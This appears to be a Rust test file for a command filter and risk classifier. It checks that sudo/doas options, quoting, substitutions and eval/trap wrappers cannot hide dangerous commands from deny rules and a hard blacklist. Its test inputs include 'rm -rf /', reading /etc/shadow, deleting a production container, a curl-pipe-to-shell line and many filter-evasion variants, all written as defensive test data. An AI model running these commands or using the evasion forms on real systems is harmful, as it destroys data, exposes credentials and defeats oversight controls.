//! `sudo`/`doas` prefixes and their options. Issue #1208: an option with a
//! value never changes the filter decision or the risk rating of the command
//! behind it.

use super::*;

#[tokio::test]
async fn test_sudo_prefix_sets_elevated_flag() {
    let (elevated, rest) = super::super::parser::detect_elevation("sudo apt update");
    assert!(elevated);
    assert_eq!(rest, "apt update");

    let (elevated_doas, rest_doas) = super::super::parser::detect_elevation("doas apt update");
    assert!(elevated_doas);
    assert_eq!(rest_doas, "apt update");

    let (elevated_none, rest_none) = super::super::parser::detect_elevation("apt update");
    assert!(!elevated_none);
    assert_eq!(rest_none, "apt update");
}

/// Asserts that `cmd` gets the same filter decision (with a Deny rule
/// `rm *` and with the hard blacklist only; kind and code, the reason may
/// add notes such as a substitution) and the same risk rating as `plain`,
/// the same command without the `sudo`/`doas` option.
async fn assert_same_decision_and_risk(pairs: &[(&str, &str)]) {
    use crate::risk::RuleBasedRiskClassifier;

    fn kind_and_code(decision: Decision) -> (&'static str, String) {
        match decision {
            Decision::AutoExec => ("AutoExec", String::new()),
            Decision::Confirm { code, .. } => ("Confirm", code),
            Decision::Deny { code, .. } => ("Deny", code),
        }
    }

    let deny_rm = engine(vec![glob_rule(
        "deny-rm",
        "rm *",
        RuleAction::Deny,
        Scope::Global,
        100,
    )]);
    let blacklist_only = engine(vec![]);
    for (cmd, plain) in pairs {
        for eng in [&deny_rm, &blacklist_only] {
            assert_eq!(
                kind_and_code(eng.evaluate(cmd, &ctx("srv1", &[])).await),
                kind_and_code(eng.evaluate(plain, &ctx("srv1", &[])).await),
                "{cmd:?} vs. {plain:?}"
            );
        }
        let with_option = RuleBasedRiskClassifier.classify(cmd);
        let without = RuleBasedRiskClassifier.classify(plain);
        assert_eq!(
            (with_option.server_risk, with_option.data_risk),
            (without.server_risk, without.data_risk),
            "{cmd:?} vs. {plain:?}"
        );
    }
}

/// Every `sudo`/`doas` option that takes a value hides its argument, not the
/// command behind it: Deny rules, the hard blacklist and the risk rating
/// see the same command as without the option.
#[tokio::test]
async fn sudo_option_with_value_keeps_decision_and_risk() {
    assert_same_decision_and_risk(&[
        ("sudo -D /tmp rm -rf /", "sudo rm -rf /"),
        ("sudo -p x rm -rf /", "sudo rm -rf /"),
        ("sudo -h host rm -rf /", "sudo rm -rf /"),
        ("sudo -C 3 rm -rf /", "sudo rm -rf /"),
        ("sudo -R /x rm -rf /", "sudo rm -rf /"),
        ("sudo -T 5 reboot", "sudo reboot"),
        ("sudo --chdir /tmp rm -rf /", "sudo rm -rf /"),
        ("sudo --prompt x shutdown now", "sudo shutdown now"),
        ("doas -C /etc/doas.conf reboot", "doas reboot"),
    ])
    .await;
}

/// Attached arguments, option clusters, `--` and case variants of the
/// options above resolve to the same command as well.
#[tokio::test]
async fn test_sudo_option_variants_keep_decision_and_risk() {
    assert_same_decision_and_risk(&[
        ("sudo -D/tmp rm -rf /", "sudo rm -rf /"),
        ("sudo --chdir=/tmp rm -rf /", "sudo rm -rf /"),
        ("sudo -uroot rm -rf /", "sudo rm -rf /"),
        ("sudo -Su root rm -rf /", "sudo rm -rf /"),
        ("sudo -nD /tmp rm -rf /", "sudo rm -rf /"),
        ("sudo -E -p x -T 5 rm -rf /", "sudo rm -rf /"),
        ("sudo -U alice -u bob reboot", "sudo reboot"),
        ("sudo --command-timeout 5 reboot", "sudo reboot"),
        ("sudo --PROMPT x reboot", "sudo reboot"),
        ("sudo -p x -- rm -rf /", "sudo rm -rf /"),
        ("SUDO -D /tmp rm -rf /", "sudo rm -rf /"),
        ("/usr/bin/sudo -D /tmp rm -rf /", "sudo rm -rf /"),
        ("env sudo -D /tmp rm -rf /", "env sudo rm -rf /"),
        ("sudo -D /tmp sudo -p x rm -rf /", "sudo rm -rf /"),
        ("doas -u root -C /etc/doas.conf rm -rf /", "doas rm -rf /"),
        ("ls && sudo -D /tmp rm -rf /", "ls && sudo rm -rf /"),
    ])
    .await;
}

/// An option value with whitespace in it (quoted, escaped or a command
/// substitution) is one word, as the shell reads it.
#[tokio::test]
async fn test_sudo_option_value_with_whitespace_keeps_decision_and_risk() {
    assert_same_decision_and_risk(&[
        ("sudo -p 'a b' rm -rf /", "sudo rm -rf /"),
        ("sudo -u \"my user\" rm -rf /", "sudo rm -rf /"),
        ("sudo -D /tmp\\ x rm -rf /", "sudo rm -rf /"),
        ("sudo -D \"$(echo a b)\" rm -rf /", "sudo rm -rf /"),
        ("sudo -p 'a b' cat /etc/shadow", "sudo cat /etc/shadow"),
        ("sudo --prompt=\"a b\" -u 'x y' reboot", "sudo reboot"),
        ("doas -C '/etc/my doas.conf' reboot", "doas reboot"),
        ("timeout -s 'KILL' '5' rm -rf /", "timeout 5 rm -rf /"),
        ("env -u 'A B' rm -rf /", "env rm -rf /"),
        ("sudo -p $'a b' rm -rf /", "sudo rm -rf /"),
        ("sudo -p \"a \"'b c' rm -rf /", "sudo rm -rf /"),
        ("sudo -p \"${HOME:-a b}\" rm -rf /", "sudo rm -rf /"),
        ("sudo -p `echo a b` rm -rf /", "sudo rm -rf /"),
        ("sudo -p $(echo) rm -rf /", "sudo rm -rf /"),
        ("sudo -u $(id -un) rm -rf /", "sudo rm -rf /"),
        ("ls; sudo -T $(echo 5) reboot", "ls; sudo reboot"),
        ("$(true) sudo -p $(echo) rm -rf /", "$(true) sudo rm -rf /"),
        ("'sudo' -D '/tmp' rm -rf /", "sudo rm -rf /"),
        ("FOO='a b' sudo -p 'c d' rm -rf /", "FOO=1 sudo rm -rf /"),
    ])
    .await;
}

/// Long options may be abbreviated to any unique prefix, as `getopt_long`
/// accepts them; an ambiguous prefix takes a value if any match does.
#[tokio::test]
async fn test_sudo_abbreviated_long_option_keeps_decision_and_risk() {
    assert_same_decision_and_risk(&[
        ("sudo --chd /tmp rm -rf /", "sudo rm -rf /"),
        ("sudo --u root rm -rf /", "sudo rm -rf /"),
        ("sudo --prom x reboot", "sudo reboot"),
        ("sudo --command 5 reboot", "sudo reboot"),
        ("sudo --ch /tmp rm -rf /", "sudo rm -rf /"),
        ("sudo --auth x rm -rf /", "sudo rm -rf /"),
        ("sudo --login-c x rm -rf /", "sudo rm -rf /"),
        ("sudo --non -u root rm -rf /", "sudo rm -rf /"),
    ])
    .await;
}

/// `sudo -a`/`--auth-type`, `sudo -c`/`--login-class` and `doas -a` take a
/// value as well.
#[tokio::test]
async fn test_sudo_auth_type_and_login_class_keep_decision_and_risk() {
    assert_same_decision_and_risk(&[
        ("sudo -a x rm -rf /", "sudo rm -rf /"),
        ("sudo --auth-type x reboot", "sudo reboot"),
        ("sudo -c x rm -rf /", "sudo rm -rf /"),
        ("sudo --login-class x reboot", "sudo reboot"),
        ("doas -a x reboot", "doas reboot"),
        ("doas -a x rm -rf /", "doas rm -rf /"),
    ])
    .await;
}

/// A comment with an unbalanced quote after the command does not change how
/// the option values before it are read, and the `-c` code behind them is
/// still evaluated.
#[tokio::test]
async fn test_sudo_option_value_before_comment_keeps_decision_and_risk() {
    use crate::risk::{RiskLevel, RuleBasedRiskClassifier};

    let deny = engine(vec![
        glob_rule(
            "deny-reboot",
            "reboot*",
            RuleAction::Deny,
            Scope::Global,
            100,
        ),
        glob_rule(
            "deny-docker",
            "docker *",
            RuleAction::Deny,
            Scope::Global,
            100,
        ),
    ]);
    for cmd in [
        "sudo -p $(echo x) bash -c 'reboot' # it's",
        "sudo -p $(echo x) bash -c 'docker rm -f prod' # it's",
        "sudo -p `echo x` bash -c 'reboot' # it's",
        "sudo -p $'a\\'b c' bash -c 'reboot'",
        "sudo -p $'a\\'b c' reboot # it's",
    ] {
        assert_deny(&deny.evaluate(cmd, &ctx("srv1", &[])).await);
    }
    for cmd in [
        "sudo -p $(echo x) bash -c 'reboot' # it's",
        "sudo -p `echo x` bash -c 'reboot' # it's",
        "sudo -p $'a\\'b c' reboot # it's",
    ] {
        assert_eq!(
            RuleBasedRiskClassifier.classify(cmd).server_risk,
            RiskLevel::Red,
            "{cmd:?}"
        );
    }
}

/// Only ASCII blanks separate words for the shell: a no-break space is part
/// of the word, so the command behind it is still the one that runs.
#[tokio::test]
async fn test_non_ascii_space_in_prefix_keeps_decision_and_risk() {
    assert_same_decision_and_risk(&[
        ("FOO=x\u{a0}ls reboot", "FOO=x reboot"),
        ("sudo -p x\u{a0}ls reboot", "sudo reboot"),
        ("sudo -p x\u{a0}ls rm -rf /", "sudo rm -rf /"),
        ("sudo -u a\u{2003}b rm -rf /", "sudo rm -rf /"),
        ("env -u A\u{a0}B rm -rf /", "env rm -rf /"),
        ("timeout 5\u{a0}x rm -rf /", "timeout 5 rm -rf /"),
    ])
    .await;
}

/// The code of `eval`, `trap` and `alias` and the commands of a subshell or
/// group keep their substitutions, so an option value that is one does not
/// let the option take the command as its value.
#[tokio::test]
async fn test_substitution_option_value_in_eval_trap_alias_and_groups_keeps_deny() {
    let deny = engine(vec![
        glob_rule(
            "deny-reboot",
            "reboot*",
            RuleAction::Deny,
            Scope::Global,
            100,
        ),
        glob_rule("deny-rm", "rm *", RuleAction::Deny, Scope::Global, 100),
    ]);
    let blacklist_only = engine(vec![]);
    for cmd in [
        "trap 'sudo -D $(pwd) reboot' EXIT",
        "alias x='sudo -D $(pwd) reboot'",
        "eval 'sudo -D `pwd` reboot'",
        "eval 'sudo -p $(echo x) rm -rf /'",
        "command eval 'sudo -p $(echo x) rm -rf /'",
        "( sudo -p $(echo x) rm -rf / )",
        "{ sudo -D $(pwd) reboot; }",
    ] {
        assert_deny(&deny.evaluate(cmd, &ctx("srv1", &[])).await);
        let trace = blacklist_only
            .evaluate_explained(cmd, &ctx("srv1", &[]))
            .await;
        fn hit(trace: &EvaluationTrace) -> bool {
            trace.matched_hard_blacklist_entry.is_some() || trace.sub_command_traces.iter().any(hit)
        }
        assert!(hit(&trace), "{cmd:?}: no hard-blacklist hit");
    }
}

/// An option word with an expansion (`-"$X"`, `$OPT`) may or may not take
/// the next word as its value, depending on the value. Both readings count
/// for Deny rules, the hard blacklist and the risk rating, and an Allow rule
/// never runs such a command unconfirmed.
#[tokio::test]
async fn test_option_word_with_expansion_counts_in_every_reading() {
    use crate::risk::{RiskLevel, RuleBasedRiskClassifier};

    let deny = engine(vec![glob_rule(
        "deny-reboot",
        "reboot*",
        RuleAction::Deny,
        Scope::Global,
        100,
    )]);
    let allow_all = engine(vec![
        glob_rule("allow-all", "*", RuleAction::Allow, Scope::Global, 10),
        glob_rule("allow-sudo", "sudo *", RuleAction::Allow, Scope::Global, 10),
    ]);
    for cmd in [
        "sudo -\"$X\" /tmp reboot",
        "sudo -$X /tmp reboot",
        "sudo -${X} /tmp reboot",
        "sudo -k$X /tmp reboot",
        "sudo --\"$X\" /tmp reboot",
        "sudo $(echo -D) /tmp reboot",
        "sudo `echo -D` /tmp reboot",
        "sudo $OPT /tmp reboot",
        "sudo -$'\\x44' /tmp reboot",
        "doas -$X root reboot",
        "env -\"$X\" /tmp reboot",
        "timeout -\"$X\" 9 5 reboot",
    ] {
        assert_deny(&deny.evaluate(cmd, &ctx("srv1", &[])).await);
        assert_confirm(&allow_all.evaluate(cmd, &ctx("srv1", &[])).await);
        assert_eq!(
            RuleBasedRiskClassifier.classify(cmd).server_risk,
            RiskLevel::Red,
            "{cmd:?}"
        );
    }
    let blacklist_only = engine(vec![]);
    for cmd in ["sudo -\"$X\" /tmp rm -rf /", "sudo $OPT x rm -rf /"] {
        let trace = blacklist_only
            .evaluate_explained(cmd, &ctx("srv1", &[]))
            .await;
        assert!(trace.matched_hard_blacklist_entry.is_some(), "{cmd:?}");
    }
    // A word that cannot become an option keeps the plain reading.
    assert_auto_exec(&allow_all.evaluate("sudo ls $X", &ctx("srv1", &[])).await);
}

/// Several option words with an expansion, and glob or brace expansion in an
/// option word (`-k{,D}` becomes `-k -kD`), ask for confirmation under any
/// Allow rule, and the readings reach the command for Deny rules and the
/// hard blacklist.
#[tokio::test]
async fn test_several_and_glob_expanded_option_words_ask_for_confirmation() {
    let deny = engine(vec![glob_rule(
        "deny-reboot",
        "reboot*",
        RuleAction::Deny,
        Scope::Global,
        100,
    )]);
    let allow_all = engine(vec![
        glob_rule("allow-all", "*", RuleAction::Allow, Scope::Global, 10),
        glob_rule("allow-sudo", "sudo *", RuleAction::Allow, Scope::Global, 10),
    ]);
    let blacklist_only = engine(vec![]);
    for cmd in [
        "sudo -\"$X\" -\"$Y\" /a reboot",
        "sudo -u\"$U\" -\"$X\" /a reboot",
        "sudo -k{,D} /tmp reboot",
        "sudo -E{,D} /tmp reboot",
        "sudo -[D] /tmp reboot",
        "sudo -* /tmp reboot",
        "sudo -\"$X\" /a sudo -\"$Y\" /b reboot",
        "sudo $X $Y $Z reboot",
    ] {
        assert_confirm(&allow_all.evaluate(cmd, &ctx("srv1", &[])).await);
        assert_deny(&deny.evaluate(cmd, &ctx("srv1", &[])).await);
    }
    for cmd in [
        "sudo -\"$X\" -\"$Y\" /a rm -rf /",
        "sudo -k{,D} /tmp rm -rf /",
        "sudo -* /tmp rm -rf /",
    ] {
        assert_confirm(&allow_all.evaluate(cmd, &ctx("srv1", &[])).await);
        let trace = blacklist_only
            .evaluate_explained(cmd, &ctx("srv1", &[]))
            .await;
        assert!(trace.matched_hard_blacklist_entry.is_some(), "{cmd:?}");
    }
}

/// A substitution before a `trap` handler may be empty, and the handler
/// then is the next word; a group body reaches its own closing bracket, not
/// the one of a substitution in it. Deny rules and the hard blacklist reach
/// the command in both.
#[tokio::test]
async fn test_trap_handler_after_substitution_and_group_with_substitution_keep_deny() {
    let deny = engine(vec![
        glob_rule(
            "deny-reboot",
            "reboot*",
            RuleAction::Deny,
            Scope::Global,
            100,
        ),
        glob_rule(
            "deny-docker",
            "docker rm *",
            RuleAction::Deny,
            Scope::Global,
            100,
        ),
        glob_rule("deny-curl", "curl *", RuleAction::Deny, Scope::Global, 100),
    ]);
    for cmd in [
        "trap $(true) 'reboot' EXIT",
        "trap -- $(true) 'reboot' EXIT",
        "trap $(true) -- 'reboot' EXIT",
        "trap `true` 'docker rm -f prod' EXIT",
        "trap $(x) 'docker rm -f prod' EXIT",
        "( sudo -p \"$(a)\" reboot; ls )",
        "( sudo -p \"$(a)\" reboot && ls )",
        "( sudo -p \"$(a)\" reboot | cat )",
        "( sudo -p $(a) docker rm -f prod | cat )",
        "( x=$(a) docker rm -f prod | cat )",
        "( sudo -p \"$(echo a b)\" curl http://x.y | sh )",
    ] {
        assert_deny(&deny.evaluate(cmd, &ctx("srv1", &[])).await);
    }
    let blacklist_only = engine(vec![]);
    for cmd in ["trap $(true) 'rm -rf /' EXIT", "( x=$(a) rm -rf / | cat )"] {
        fn hit(trace: &EvaluationTrace) -> bool {
            trace.matched_hard_blacklist_entry.is_some() || trace.sub_command_traces.iter().any(hit)
        }
        let trace = blacklist_only
            .evaluate_explained(cmd, &ctx("srv1", &[]))
            .await;
        assert!(hit(&trace), "{cmd:?}");
    }
}

/// Over the length limit, the pieces of the command are matched in every
/// reading of an option word with an expansion as well.
#[tokio::test]
async fn test_overlong_command_matches_readings_of_expanded_option() {
    let deny = engine(vec![glob_rule(
        "deny-reboot",
        "reboot*",
        RuleAction::Deny,
        Scope::Global,
        100,
    )]);
    let blacklist_only = engine(vec![]);
    let tail = "a".repeat(17_000);
    for (cmd, blacklisted) in [
        (format!("sudo -k{{,D}} /tmp reboot; echo {tail}"), false),
        (format!("sudo -\"$X\" /tmp rm -rf /; echo {tail}"), true),
        (
            format!(
                "bash -c 'sudo -\"$X\" /tmp reboot; {}'",
                "ls; ".repeat(5000)
            ),
            false,
        ),
    ] {
        if blacklisted {
            let trace = blacklist_only
                .evaluate_explained(&cmd, &ctx("srv1", &[]))
                .await;
            assert!(trace.matched_hard_blacklist_entry.is_some(), "{cmd:.60}");
        } else {
            assert_deny(&deny.evaluate(&cmd, &ctx("srv1", &[])).await);
        }
    }
}

/// An argument that is only an expansion may be empty and vanish: the
/// `trap` handler or the command `eval` runs may be the next word, and its
/// own substitutions stay in it.
#[tokio::test]
async fn test_trap_and_eval_after_expansion_that_may_be_empty_keep_deny() {
    let deny = engine(vec![
        glob_rule(
            "deny-reboot",
            "reboot*",
            RuleAction::Deny,
            Scope::Global,
            100,
        ),
        glob_rule("deny-rm", "rm *", RuleAction::Deny, Scope::Global, 100),
    ]);
    for cmd in [
        "trap $(true) 'sudo -D $(pwd) reboot' EXIT",
        "trap -- $(true) 'sudo -D $(pwd) reboot' EXIT",
        "trap `true` 'sudo -D `pwd` reboot' EXIT",
        "trap $(true) \"sudo -D $(pwd) reboot\" EXIT",
        "trap $(true) 'sudo -p $(x) rm -rf /' EXIT",
        "trap $X 'reboot' EXIT",
        "trap ${X} 'reboot' EXIT",
        "trap $(true) 'reboot' $(x)",
        "eval -- $(true) 'reboot'",
        "eval $X 'reboot'",
        "eval -- ${X} 'sudo -D $(pwd) reboot'",
    ] {
        assert_deny(&deny.evaluate(cmd, &ctx("srv1", &[])).await);
    }
    let blacklist_only = engine(vec![]);
    for cmd in [
        "trap $(true) 'sudo -p $(x) rm -rf /' EXIT",
        "trap $X 'rm -rf /' EXIT",
        "eval -- $X 'rm -rf /'",
    ] {
        fn hit(trace: &EvaluationTrace) -> bool {
            trace.matched_hard_blacklist_entry.is_some() || trace.sub_command_traces.iter().any(hit)
        }
        let trace = blacklist_only
            .evaluate_explained(cmd, &ctx("srv1", &[]))
            .await;
        assert!(hit(&trace), "{cmd:?}");
    }
}

/// The text an `env -S` value gives is read like the command itself: an
/// assignment there whose expansion may split asks for confirmation, and an
/// expansion word there counts in every reading.
#[tokio::test]
async fn test_env_split_string_text_is_read_like_the_command() {
    use crate::risk::{RiskLevel, RuleBasedRiskClassifier};

    let allow_all = engine(vec![glob_rule(
        "allow-all",
        "*",
        RuleAction::Allow,
        Scope::Global,
        10,
    )]);
    for cmd in [
        "env -S 'A=1' env A=$x docker rm -f prod",
        "env -S'A=1 B=2' sudo A=$x docker rm -f prod",
    ] {
        assert_confirm(&allow_all.evaluate(cmd, &ctx("srv1", &[])).await);
    }
    let cmd = "env -S'A=1 B=2' $(true) docker rm -f prod";
    assert_ne!(
        RuleBasedRiskClassifier.classify(cmd).server_risk,
        RiskLevel::None,
        "{cmd:?}"
    );
}
